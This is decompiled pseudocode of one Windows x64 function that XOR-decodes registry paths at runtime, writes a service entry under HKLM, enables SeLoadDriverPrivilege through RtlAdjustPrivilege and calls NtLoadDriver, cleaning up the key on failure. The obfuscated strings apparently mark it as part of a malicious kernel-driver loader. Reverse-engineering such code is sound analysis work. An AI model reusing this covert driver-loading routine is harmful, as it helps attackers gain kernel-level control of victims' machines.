// FUN_14004cc70 @ 14004cc70  size=0xdb4

/* WARNING: Function: __security_check_cookie replaced with injection: security_check_cookie */
/* WARNING: Type propagation algorithm not settling */
/* WARNING: Globals starting with '_' overlap smaller symbols at the same address */

ulonglong FUN_14004cc70(undefined8 *param_1,undefined8 *param_2)

{
  code *pcVar1;
  undefined1 auVar2 [32];
  undefined1 auVar3 [32];
  DWORD cbData;
  undefined4 uVar4;
  undefined4 uVar5;
  LSTATUS LVar6;
  uint uVar7;
  undefined8 *puVar8;
  ushort *puVar9;
  LPCWSTR pWVar10;
  byte *lpModuleName;
  HMODULE pHVar11;
  undefined8 *******pppppppuVar12;
  LPCWSTR ******pppppppWVar13;
  undefined2 *lpData;
  ulonglong uVar14;
  undefined1 auVar15 [16];
  undefined1 auVar16 [16];
  ulonglong uVar17;
  ulonglong uVar27;
  ulonglong uVar28;
  ulonglong uVar29;
  undefined1 auVar20 [16];
  ulonglong uVar18;
  ulonglong uVar30;
  undefined1 auVar21 [16];
  ulonglong uVar19;
  ulonglong uVar31;
  undefined1 auVar22 [16];
  undefined1 auVar23 [16];
  undefined1 auVar24 [16];
  undefined1 auVar25 [16];
  undefined1 auVar26 [16];
  short sVar32;
  short sVar34;
  undefined1 auVar33 [16];
  short sVar35;
  short sVar38;
  undefined1 auVar36 [16];
  undefined1 auVar37 [16];
  short sVar39;
  undefined1 auVar40 [16];
  undefined1 auVar41 [16];
  short sVar42;
  undefined1 in_ZMM3 [64];
  ulonglong uVar43;
  uint uVar44;
  undefined1 auVar45 [16];
  undefined1 auVar46 [16];
  undefined1 auVar47 [16];
  undefined1 auVar48 [16];
  undefined1 auVar49 [16];
  undefined1 auVar50 [16];
  undefined1 auVar51 [16];
  undefined1 auStackY_258 [32];
  undefined1 local_228 [16];
  undefined1 local_218 [16];
  undefined1 local_208 [16];
  undefined1 local_1f8 [16];
  undefined1 local_1e8 [16];
  undefined8 local_1d8;
  ulonglong local_1d0;
  LPCWSTR ******local_1c8 [3];
  ulonglong local_1b0;
  undefined8 local_1a8 [2];
  undefined8 local_198;
  ulonglong local_190;
  undefined1 local_188 [16];
  ulonglong local_170;
  uint local_168 [2];
  undefined8 uStack_160;
  undefined8 local_158;
  undefined8 uStack_150;
  undefined8 local_148;
  undefined8 uStack_140;
  undefined8 local_138;
  undefined6 uStack_130;
  undefined2 uStack_12a;
  undefined6 uStack_128;
  undefined2 uStack_122;
  undefined8 uStack_120;
  undefined8 local_118;
  undefined2 uStack_110;
  undefined6 uStack_10e;
  undefined2 uStack_108;
  undefined8 uStack_106;
  ushort local_f8;
  undefined6 uStack_f6;
  undefined8 local_e8;
  ulonglong local_e0;
  undefined8 *******local_d8 [3];
  ulonglong local_c0;
  ulonglong local_b8;
  
  local_b8 = DAT_14013bd80 ^ (ulonglong)auStackY_258;
  local_168[0] = 0;
  local_168[1] = 0;
  uStack_160 = 0;
  local_158 = 0;
  uStack_150 = 0;
  local_148 = 0;
  uStack_140 = 0;
  local_138 = 0;
  uStack_130 = 0;
  uStack_12a = 0;
  uStack_128 = 0;
  uVar14 = 0;
  local_188 = _DAT_1400f8690;
  auVar36 = local_188;
  local_218 = _DAT_1400f86a0;
  auVar33 = local_218;
  local_1f8._8_8_ = 0x40e640e640e640e6;
  local_1f8._0_8_ = 0x40e640e640e640e6;
  local_218._0_4_ = DAT_1400f86a0._0_4_;
  uVar4 = local_218._0_4_;
  local_188._0_4_ = DAT_1400f8690._0_4_;
  uVar5 = local_188._0_4_;
  do {
    uVar43 = uVar14 + 1;
    uVar7 = (uint)(uVar14 >> 0x20);
    uVar44 = (uint)(uVar43 >> 0x20);
    auVar40._4_4_ = (int)uVar43;
    auVar40._0_4_ = (int)uVar14;
    auVar40._8_4_ = uVar7;
    auVar40._12_4_ = uVar44;
    auVar40 = pshuflw(in_ZMM3._0_16_,auVar40,0xd8);
    sVar32 = (short)DAT_1400f86a0;
    sVar39 = auVar40._0_2_ * sVar32;
    sVar34 = DAT_1400f86a0._2_2_;
    sVar42 = auVar40._2_2_ * sVar34;
    auVar41._4_4_ = (int)(uVar43 >> 1);
    auVar41._0_4_ = (int)(uVar14 >> 1);
    auVar41._8_4_ = uVar7 >> 1;
    auVar41._12_4_ = uVar44 >> 1;
    auVar40 = pshuflw(ZEXT416((uint)local_218._0_4_),auVar41,0xd8);
    sVar35 = (short)DAT_1400f8690;
    sVar38 = DAT_1400f8690._2_2_;
    *(uint *)((longlong)local_168 + uVar14 * 2) =
         *(uint *)(L"SYSTEM\\CurrentControlSet\\Services\\" + uVar14) ^
         CONCAT22(auVar40._2_2_ * sVar38 + sVar42 + 0x40e6,auVar40._0_2_ * sVar35 + sVar39 + 0x40e6)
    ;
    uVar43 = uVar14 + 2;
    uVar17 = uVar14 + 3;
    auVar16._8_8_ = uVar17;
    auVar16._0_8_ = uVar43;
    auVar15._0_4_ = (undefined4)(uVar43 >> 1);
    uVar7 = (uint)(uVar43 >> 0x20);
    uVar44 = (uint)(uVar17 >> 0x20);
    auVar15._12_4_ = uVar44 >> 1;
    auVar15._4_4_ = (int)(uVar17 >> 1);
    auVar15._8_4_ = uVar7 >> 1;
    auVar41 = pshuflw(ZEXT416(CONCAT22(sVar42,sVar39)),auVar15,0xd8);
    auVar48._4_4_ = (int)uVar17;
    auVar48._0_4_ = (int)uVar43;
    auVar48._8_4_ = uVar7;
    auVar48._12_4_ = uVar44;
    auVar40 = pshuflw(auVar16,auVar48,0xd8);
    uVar7 = CONCAT22(auVar41._2_2_ * sVar38 + auVar40._2_2_ * sVar34 + 0x40e6,
                     auVar41._0_2_ * sVar35 + auVar40._0_2_ * sVar32 + 0x40e6);
    in_ZMM3._0_16_ = ZEXT416(uVar7);
    *(uint *)((longlong)local_168 + uVar14 * 2 + 4) =
         *(uint *)(L"SYSTEM\\CurrentControlSet\\Services\\" + uVar14 + 2) ^ uVar7;
    uVar14 = uVar14 + 4;
  } while (uVar14 < 0x20);
  for (; uVar14 < 0x23; uVar14 = uVar14 + 1) {
    *(wchar_t *)((longlong)local_168 + uVar14 * 2) =
         (short)(uVar14 >> 1) * 0x13 + (short)uVar14 * 0x35 + 0x40e6U ^
         L"SYSTEM\\CurrentControlSet\\Services\\"[uVar14];
  }
  local_218 = auVar33;
  local_188 = auVar36;
  puVar8 = FUN_14004eee0((longlong)local_168,(undefined8 *)local_1e8);
  FUN_140008210(local_1c8,puVar8,param_2);
  if (local_1d0 < 8) {
LAB_14004cef1:
    local_1d8 = 0;
    local_1d0 = 7;
    auVar33._14_2_ = 0;
    auVar33._0_14_ = local_1e8._2_14_;
    local_1e8 = auVar33 << 0x10;
    local_1f8._8_2_ = 0x425e;
    local_1f8._0_8_ = 0x424a41de41a64138;
    puVar9 = FUN_14004e580((ushort *)local_1f8,&local_f8);
    FUN_140008210(local_1a8,(undefined8 *)puVar9,param_1);
    if (7 < local_e0) {
      if ((0xfff < local_e0 * 2 + 2) &&
         (0x1f < (CONCAT62(uStack_f6,local_f8) - *(longlong *)(CONCAT62(uStack_f6,local_f8) + -8)) -
                 8U)) goto LAB_14004da1c;
      FUN_1400aa6c0();
    }
    local_e8 = 0;
    local_e0 = 7;
    local_f8 = 0;
    pppppppWVar13 = (LPCWSTR ******)local_1c8;
    if (7 < local_1b0) {
      pppppppWVar13 = local_1c8[0];
    }
    LVar6 = RegCreateKeyW((HKEY)0xffffffff80000002,(LPCWSTR)pppppppWVar13,(PHKEY)local_218);
    if (LVar6 == 0) {
      cbData = (int)local_198 * 2;
      lpData = (undefined2 *)local_1a8;
      if (7 < local_190) {
        lpData = (undefined2 *)CONCAT62(local_1a8[0]._2_6_,(undefined2)local_1a8[0]);
      }
      uVar14 = (ulonglong)DAT_1400f8190;
      uVar27 = DAT_1400f8190._8_8_;
      auVar36._0_4_ = (undefined4)(uVar14 >> 1);
      auVar36._12_4_ = DAT_1400f8190._12_4_ >> 1;
      auVar36._4_4_ = (int)(uVar27 >> 1);
      auVar36._8_4_ = DAT_1400f8190._4_4_ >> 1;
      auVar36 = pshuflw(ZEXT416((uint)uVar5),auVar36,0xd8);
      uVar43 = (ulonglong)DAT_1400f81a0;
      uVar28 = DAT_1400f81a0._8_8_;
      auVar50._0_4_ = (undefined4)(uVar43 >> 1);
      auVar50._12_4_ = DAT_1400f81a0._12_4_ >> 1;
      auVar50._4_4_ = (int)(uVar28 >> 1);
      auVar50._8_4_ = DAT_1400f81a0._4_4_ >> 1;
      auVar33 = pshuflw(ZEXT416((uint)uVar4),auVar50,0xd8);
      local_1e8._0_8_ =
           CONCAT44(CONCAT22(auVar33._2_2_ * sVar38 + sVar34 * 3 + 0x44ea,
                             auVar33._0_2_ * sVar35 + sVar32 * 2 + 0x44ea),
                    CONCAT22(auVar36._2_2_ * sVar38 + sVar34 + 0x44ea,
                             auVar36._0_2_ * sVar35 + 0x44ea)) ^ 0x670061006d0049;
      uVar17 = (ulonglong)DAT_1400f81b0;
      uVar29 = DAT_1400f81b0._8_8_;
      auVar20._0_4_ = (undefined4)(uVar17 >> 1);
      auVar20._12_4_ = DAT_1400f81b0._12_4_ >> 1;
      auVar20._4_4_ = (int)(uVar29 >> 1);
      auVar20._8_4_ = DAT_1400f81b0._4_4_ >> 1;
      auVar33 = pshuflw(ZEXT416((uint)uVar4),auVar20,0xd8);
      local_1e8._8_4_ =
           CONCAT22(auVar33._2_2_ * sVar38 + sVar34 * 5 + 0x44ea,
                    auVar33._0_2_ * sVar35 + sVar32 * 4 + 0x44ea) ^ 0x500065;
      uVar18 = (ulonglong)DAT_1400f81c0;
      uVar30 = DAT_1400f81c0._8_8_;
      auVar21._0_4_ = (undefined4)(uVar18 >> 1);
      auVar21._12_4_ = DAT_1400f81c0._12_4_ >> 1;
      auVar21._4_4_ = (int)(uVar30 >> 1);
      auVar21._8_4_ = DAT_1400f81c0._4_4_ >> 1;
      auVar33 = pshuflw(ZEXT416((uint)uVar4),auVar21,0xd8);
      local_1e8._12_4_ =
           CONCAT22(auVar33._2_2_ * sVar38 + sVar34 * 7 + 0x44ea,
                    auVar33._0_2_ * sVar35 + sVar32 * 6 + 0x44ea) ^ 0x740061;
      auVar33 = ZEXT416(CONCAT22(sVar34 * 9,sVar32 * 8));
      uVar19 = (ulonglong)DAT_1400f81d0;
      uVar31 = DAT_1400f81d0._8_8_;
      auVar22._0_4_ = (undefined4)(uVar19 >> 1);
      auVar22._12_4_ = DAT_1400f81d0._12_4_ >> 1;
      auVar22._4_4_ = (int)(uVar31 >> 1);
      auVar22._8_4_ = DAT_1400f81d0._4_4_ >> 1;
      auVar36 = pshuflw(ZEXT416((uint)uVar4),auVar22,0xd8);
      local_1d8 = CONCAT44(local_1d8._4_4_,
                           CONCAT22(auVar36._2_2_ * sVar38 + sVar34 * 9 + 0x44ea,
                                    auVar36._0_2_ * sVar35 + sVar32 * 8 + 0x44ea)) ^ 0x68;
      pWVar10 = (LPCWSTR)FUN_14004e6a0((ushort *)local_1e8,(ushort *)local_188);
      if (7 < *(ulonglong *)(pWVar10 + 0xc)) {
        pWVar10 = *(LPCWSTR *)pWVar10;
      }
      LVar6 = RegSetKeyValueW((HKEY)local_218._0_8_,(LPCWSTR)0x0,pWVar10,2,lpData,cbData);
      if (7 < local_170) {
        if ((0xfff < local_170 * 2 + 2) &&
           (0x1f < (local_188._0_8_ - *(longlong *)(local_188._0_8_ + -8)) - 8U))
        goto LAB_14004da1c;
        FUN_1400aa6c0();
      }
      if (LVar6 != 0) {
        RegCloseKey((HKEY)local_218._0_8_);
LAB_14004d27b:
        pppppppWVar13 = (LPCWSTR ******)local_1c8;
        if (7 < local_1b0) {
          pppppppWVar13 = local_1c8[0];
        }
        RegDeleteTreeW((HKEY)0xffffffff80000002,(LPCWSTR)pppppppWVar13);
        goto LAB_14004d2a2;
      }
      local_1f8._8_2_ = 0x4909;
      local_1f8._0_8_ = 0x48a448fc483d485b;
      pWVar10 = (LPCWSTR)FUN_14004e610((ushort *)local_1f8,(ushort *)local_1e8);
      if (7 < *(ulonglong *)(pWVar10 + 0xc)) {
        pWVar10 = *(LPCWSTR *)pWVar10;
      }
      LVar6 = RegSetKeyValueW((HKEY)local_218._0_8_,(LPCWSTR)0x0,pWVar10,4,&DAT_1400f8428,4);
      if (7 < local_1d0) {
        if ((0xfff < local_1d0 * 2 + 2) &&
           (0x1f < (local_1e8._0_8_ - *(longlong *)(local_1e8._0_8_ + -8)) - 8U))
        goto LAB_14004da1c;
        FUN_1400aa6c0();
      }
      RegCloseKey((HKEY)local_218._0_8_);
      if (LVar6 != 0) goto LAB_14004d27b;
      local_1f8._0_10_ = ZEXT810(0);
      if (DAT_14013bdd8 < 6) {
        uVar14 = 0;
        do {
          local_1f8[uVar14] =
               (char)(uVar14 >> 2) * '\r' + '\x0e' + (char)uVar14 * '%' ^ "ntdll.dll"[uVar14];
          uVar14 = uVar14 + 1;
        } while (uVar14 < 10);
      }
      else {
        auVar2 = vpmovzxbw_avx2(ZEXT416(0x100));
        auVar3 = vpmovzxbw_avx2((undefined1  [16])
                                s_________________HHHHHHHHHHHHHHHH_1400f8200._16_16_);
        auVar2 = vpmullw_avx2(auVar2,auVar3);
        auVar33 = vpmovwb_avx512vl(auVar2);
        auVar45._0_8_ = uVar14 >> 2;
        auVar45._8_8_ = uVar27 >> 2;
        auVar36 = pshufb(auVar45,_DAT_1400f81f0);
        auVar2 = vpmovzxbw_avx2(auVar36);
        auVar3 = vpmovzxbw_avx2((undefined1  [16])
                                s_________________HHHHHHHHHHHHHHHH_1400f8200._0_16_);
        auVar2 = vpmullw_avx2(auVar2,auVar3);
        auVar36 = vpmovwb_avx512vl(auVar2);
        auVar2 = vpmovzxbw_avx2(ZEXT416(0x302));
        auVar3 = vpmovzxbw_avx2((undefined1  [16])
                                s_________________HHHHHHHHHHHHHHHH_1400f8200._16_16_);
        auVar2 = vpmullw_avx2(auVar2,auVar3);
        auVar40 = vpmovwb_avx512vl(auVar2);
        auVar46._0_8_ = uVar43 >> 2;
        auVar46._8_8_ = uVar28 >> 2;
        auVar41 = pshufb(auVar46,_DAT_1400f81f0);
        auVar2 = vpmovzxbw_avx2(auVar41);
        auVar3 = vpmovzxbw_avx2((undefined1  [16])
                                s_________________HHHHHHHHHHHHHHHH_1400f8200._0_16_);
        auVar2 = vpmullw_avx2(auVar2,auVar3);
        auVar41 = vpmovwb_avx512vl(auVar2);
        auVar2 = vpmovzxbw_avx2(ZEXT416(0x504));
        auVar3 = vpmovzxbw_avx2((undefined1  [16])
                                s_________________HHHHHHHHHHHHHHHH_1400f8200._16_16_);
        auVar2 = vpmullw_avx2(auVar2,auVar3);
        auVar15 = vpmovwb_avx512vl(auVar2);
        auVar47._0_8_ = uVar17 >> 2;
        auVar47._8_8_ = uVar29 >> 2;
        auVar48 = pshufb(auVar47,_DAT_1400f81f0);
        auVar2 = vpmovzxbw_avx2(auVar48);
        auVar3 = vpmovzxbw_avx2((undefined1  [16])
                                s_________________HHHHHHHHHHHHHHHH_1400f8200._0_16_);
        auVar2 = vpmullw_avx2(auVar2,auVar3);
        auVar48 = vpmovwb_avx512vl(auVar2);
        auVar2 = vpmovzxbw_avx2(ZEXT416(0x706));
        auVar3 = vpmovzxbw_avx2((undefined1  [16])
                                s_________________HHHHHHHHHHHHHHHH_1400f8200._16_16_);
        auVar2 = vpmullw_avx2(auVar2,auVar3);
        auVar16 = vpmovwb_avx512vl(auVar2);
        auVar49._0_8_ = uVar18 >> 2;
        auVar49._8_8_ = uVar30 >> 2;
        auVar50 = pshufb(auVar49,_DAT_1400f81f0);
        auVar2 = vpmovzxbw_avx2(auVar50);
        auVar3 = vpmovzxbw_avx2((undefined1  [16])
                                s_________________HHHHHHHHHHHHHHHH_1400f8200._0_16_);
        auVar2 = vpmullw_avx2(auVar2,auVar3);
        auVar50 = vpmovwb_avx512vl(auVar2);
        local_1f8._0_8_ =
             CONCAT26(CONCAT11(auVar50[1] + auVar16[1] + '\x0e',auVar50[0] + auVar16[0] + '\x0e'),
                      CONCAT24(CONCAT11(auVar48[1] + auVar15[1] + '\x0e',
                                        auVar48[0] + auVar15[0] + '\x0e'),
                               CONCAT22(CONCAT11(auVar41[1] + auVar40[1] + '\x0e',
                                                 auVar41[0] + auVar40[0] + '\x0e'),
                                        CONCAT11(auVar36[1] + auVar33[1] + '\x0e',
                                                 auVar36[0] + auVar33[0] + '\x0e')))) ^
             0x6c642e6c6c64746e;
        auVar2 = vpmovzxbw_avx2(ZEXT416(0x908));
        auVar3 = vpmovzxbw_avx2((undefined1  [16])
                                s_________________HHHHHHHHHHHHHHHH_1400f8200._16_16_);
        auVar2 = vpmullw_avx2(auVar2,auVar3);
        auVar33 = vpmovwb_avx512vl(auVar2);
        auVar51._0_8_ = uVar19 >> 2;
        auVar51._8_8_ = uVar31 >> 2;
        auVar36 = pshufb(auVar51,_DAT_1400f81f0);
        auVar2 = vpmovzxbw_avx2(auVar36);
        auVar3 = vpmovzxbw_avx2((undefined1  [16])
                                s_________________HHHHHHHHHHHHHHHH_1400f8200._0_16_);
        auVar2 = vpmullw_avx2(auVar2,auVar3);
        auVar36 = vpmovwb_avx512vl(auVar2);
        local_1f8._8_2_ =
             CONCAT11(auVar36[1] + auVar33[1] + '\x0e',auVar36[0] + auVar33[0] + '\x0e') ^ 0x6c;
      }
      lpModuleName = FUN_14004e490(local_1f8,local_1e8);
      if (0xf < *(ulonglong *)(lpModuleName + 0x18)) {
        lpModuleName = *(byte **)lpModuleName;
      }
      pHVar11 = GetModuleHandleA((LPCSTR)lpModuleName);
      if (0xf < local_1d0) {
        if ((0xfff < local_1d0 + 1) &&
           (0x1f < (local_1e8._0_8_ - *(longlong *)(local_1e8._0_8_ + -8)) - 8U))
        goto LAB_14004da1c;
        FUN_1400aa6c0();
      }
      if (pHVar11 == (HMODULE)0x0) {
        pppppppWVar13 = (LPCWSTR ******)local_1c8;
        if (7 < local_1b0) {
          pppppppWVar13 = local_1c8[0];
        }
        RegDeleteTreeW((HKEY)0xffffffff80000002,(LPCWSTR)pppppppWVar13);
        uVar14 = 0xc0000001;
      }
      else {
        uVar7 = RtlAdjustPrivilege(10,1,0,local_228);
        uVar14 = (ulonglong)uVar7;
        if ((int)uVar7 < 0) {
          pppppppWVar13 = (LPCWSTR ******)local_1c8;
          if (7 < local_1b0) {
            pppppppWVar13 = local_1c8[0];
          }
          RegDeleteTreeW((HKEY)0xffffffff80000002,(LPCWSTR)pppppppWVar13);
        }
        else {
          uVar14 = 0;
          local_168[0] = 0;
          local_168[1] = 0;
          uStack_160 = 0;
          local_158 = 0;
          uStack_150 = 0;
          local_148 = 0;
          uStack_140 = 0;
          local_138 = 0;
          uStack_130 = 0;
          uStack_12a = 0;
          uStack_128 = 0;
          uStack_122 = 0;
          uStack_120 = 0;
          local_118 = 0;
          uStack_110 = 0;
          uStack_10e = 0;
          uStack_108 = 0;
          uStack_106 = 0;
          local_1e8 = ZEXT416((uint)uVar5);
          local_1f8 = ZEXT416((uint)uVar4);
          local_188._8_8_ = 0x52e552e552e552e5;
          local_188._0_8_ = 0x52e552e552e552e5;
          do {
            uVar43 = uVar14 + 1;
            uVar7 = (uint)(uVar14 >> 0x20);
            uVar44 = (uint)(uVar43 >> 0x20);
            auVar23._4_4_ = (int)uVar43;
            auVar23._0_4_ = (int)uVar14;
            auVar23._8_4_ = uVar7;
            auVar23._12_4_ = uVar44;
            auVar33 = pshuflw(auVar33,auVar23,0xd8);
            sVar39 = auVar33._0_2_ * sVar32;
            sVar42 = auVar33._2_2_ * sVar34;
            auVar24._4_4_ = (int)(uVar43 >> 1);
            auVar24._0_4_ = (int)(uVar14 >> 1);
            auVar24._8_4_ = uVar7 >> 1;
            auVar24._12_4_ = uVar44 >> 1;
            auVar33 = pshuflw(ZEXT416((uint)uVar4),auVar24,0xd8);
            *(uint *)((longlong)local_168 + uVar14 * 2) =
                 *(uint *)(L"\\Registry\\Machine\\System\\CurrentControlSet\\Services\\" + uVar14) ^
                 CONCAT22(auVar33._2_2_ * sVar38 + sVar42 + 0x52e5,
                          auVar33._0_2_ * sVar35 + sVar39 + 0x52e5);
            uVar43 = uVar14 + 2;
            uVar17 = uVar14 + 3;
            auVar37._8_8_ = uVar17;
            auVar37._0_8_ = uVar43;
            auVar25._0_4_ = (undefined4)(uVar43 >> 1);
            uVar7 = (uint)(uVar43 >> 0x20);
            uVar44 = (uint)(uVar17 >> 0x20);
            auVar25._12_4_ = uVar44 >> 1;
            auVar25._4_4_ = (int)(uVar17 >> 1);
            auVar25._8_4_ = uVar7 >> 1;
            auVar36 = pshuflw(ZEXT416(CONCAT22(sVar42,sVar39)),auVar25,0xd8);
            auVar26._4_4_ = (int)uVar17;
            auVar26._0_4_ = (int)uVar43;
            auVar26._8_4_ = uVar7;
            auVar26._12_4_ = uVar44;
            auVar33 = pshuflw(auVar37,auVar26,0xd8);
            uVar7 = CONCAT22(auVar36._2_2_ * sVar38 + auVar33._2_2_ * sVar34 + 0x52e5,
                             auVar36._0_2_ * sVar35 + auVar33._0_2_ * sVar32 + 0x52e5);
            auVar33 = ZEXT416(uVar7);
            *(uint *)((longlong)local_168 + uVar14 * 2 + 4) =
                 *(uint *)(L"\\Registry\\Machine\\System\\CurrentControlSet\\Services\\" +
                          uVar14 + 2) ^ uVar7;
            uVar14 = uVar14 + 4;
          } while (uVar14 < 0x34);
          for (; uVar14 < 0x35; uVar14 = uVar14 + 1) {
            *(wchar_t *)((longlong)local_168 + uVar14 * 2) =
                 (short)(uVar14 >> 1) * 0x13 + (short)uVar14 * 0x35 + 0x52e5U ^
                 L"\\Registry\\Machine\\System\\CurrentControlSet\\Services\\"[uVar14];
          }
          puVar8 = FUN_1400507c0((longlong)local_168,(undefined8 *)local_1e8);
          FUN_140008210(local_d8,puVar8,param_2);
          FUN_140003200((longlong *)local_1e8);
          pppppppuVar12 = local_d8;
          if (7 < local_c0) {
            pppppppuVar12 = local_d8[0];
          }
          RtlInitUnicodeString(local_208,pppppppuVar12);
          uVar7 = NtLoadDriver(local_208);
          uVar14 = (ulonglong)uVar7;
          if ((int)uVar7 < 0) {
            pppppppWVar13 = (LPCWSTR ******)local_1c8;
            if (7 < local_1b0) {
              pppppppWVar13 = local_1c8[0];
            }
            RegDeleteTreeW((HKEY)0xffffffff80000002,(LPCWSTR)pppppppWVar13);
          }
          FUN_140003200((longlong *)local_d8);
        }
      }
    }
    else {
LAB_14004d2a2:
      uVar14 = 0xc000014d;
    }
    if (7 < local_190) {
      if ((0xfff < local_190 * 2 + 2) &&
         (0x1f < (CONCAT62(local_1a8[0]._2_6_,(undefined2)local_1a8[0]) -
                 *(longlong *)(CONCAT62(local_1a8[0]._2_6_,(undefined2)local_1a8[0]) + -8)) - 8U))
      goto LAB_14004da0e;
      FUN_1400aa6c0();
    }
    local_198 = 0;
    local_190 = 7;
    local_1a8[0]._0_2_ = 0;
    if (local_1b0 < 8) {
                    /* WARNING: Read-only address (ram,0x0001400f8190) is written */
                    /* WARNING: Read-only address (ram,0x0001400f81a0) is written */
                    /* WARNING: Read-only address (ram,0x0001400f81b0) is written */
                    /* WARNING: Read-only address (ram,0x0001400f81c0) is written */
                    /* WARNING: Read-only address (ram,0x0001400f81d0) is written */
                    /* WARNING: Read-only address (ram,0x0001400f81f0) is written */
                    /* WARNING: Read-only address (ram,0x0001400f8200) is written */
                    /* WARNING: Read-only address (ram,0x0001400f8210) is written */
                    /* WARNING: Read-only address (ram,0x0001400f8690) is written */
                    /* WARNING: Read-only address (ram,0x0001400f86a0) is written */
      return uVar14;
    }
    if ((local_1b0 * 2 + 2 < 0x1000) ||
       ((ulonglong)((longlong)local_1c8[0] + (-8 - (longlong)local_1c8[0][-1])) < 0x20)) {
      FUN_1400aa6c0();
      return uVar14;
    }
  }
  else {
    if ((local_1d0 * 2 + 2 < 0x1000) ||
       ((local_1e8._0_8_ - *(longlong *)(local_1e8._0_8_ + -8)) - 8U < 0x20)) {
      FUN_1400aa6c0();
      goto LAB_14004cef1;
    }
LAB_14004da0e:
    pcVar1 = (code *)swi(0x29);
    (*pcVar1)(5);
  }
  pcVar1 = (code *)swi(0x29);
  (*pcVar1)(5);
LAB_14004da1c:
  pcVar1 = (code *)swi(0x29);
  (*pcVar1)(5);
  pcVar1 = (code *)swi(3);
  uVar14 = (*pcVar1)();
  return uVar14;
}


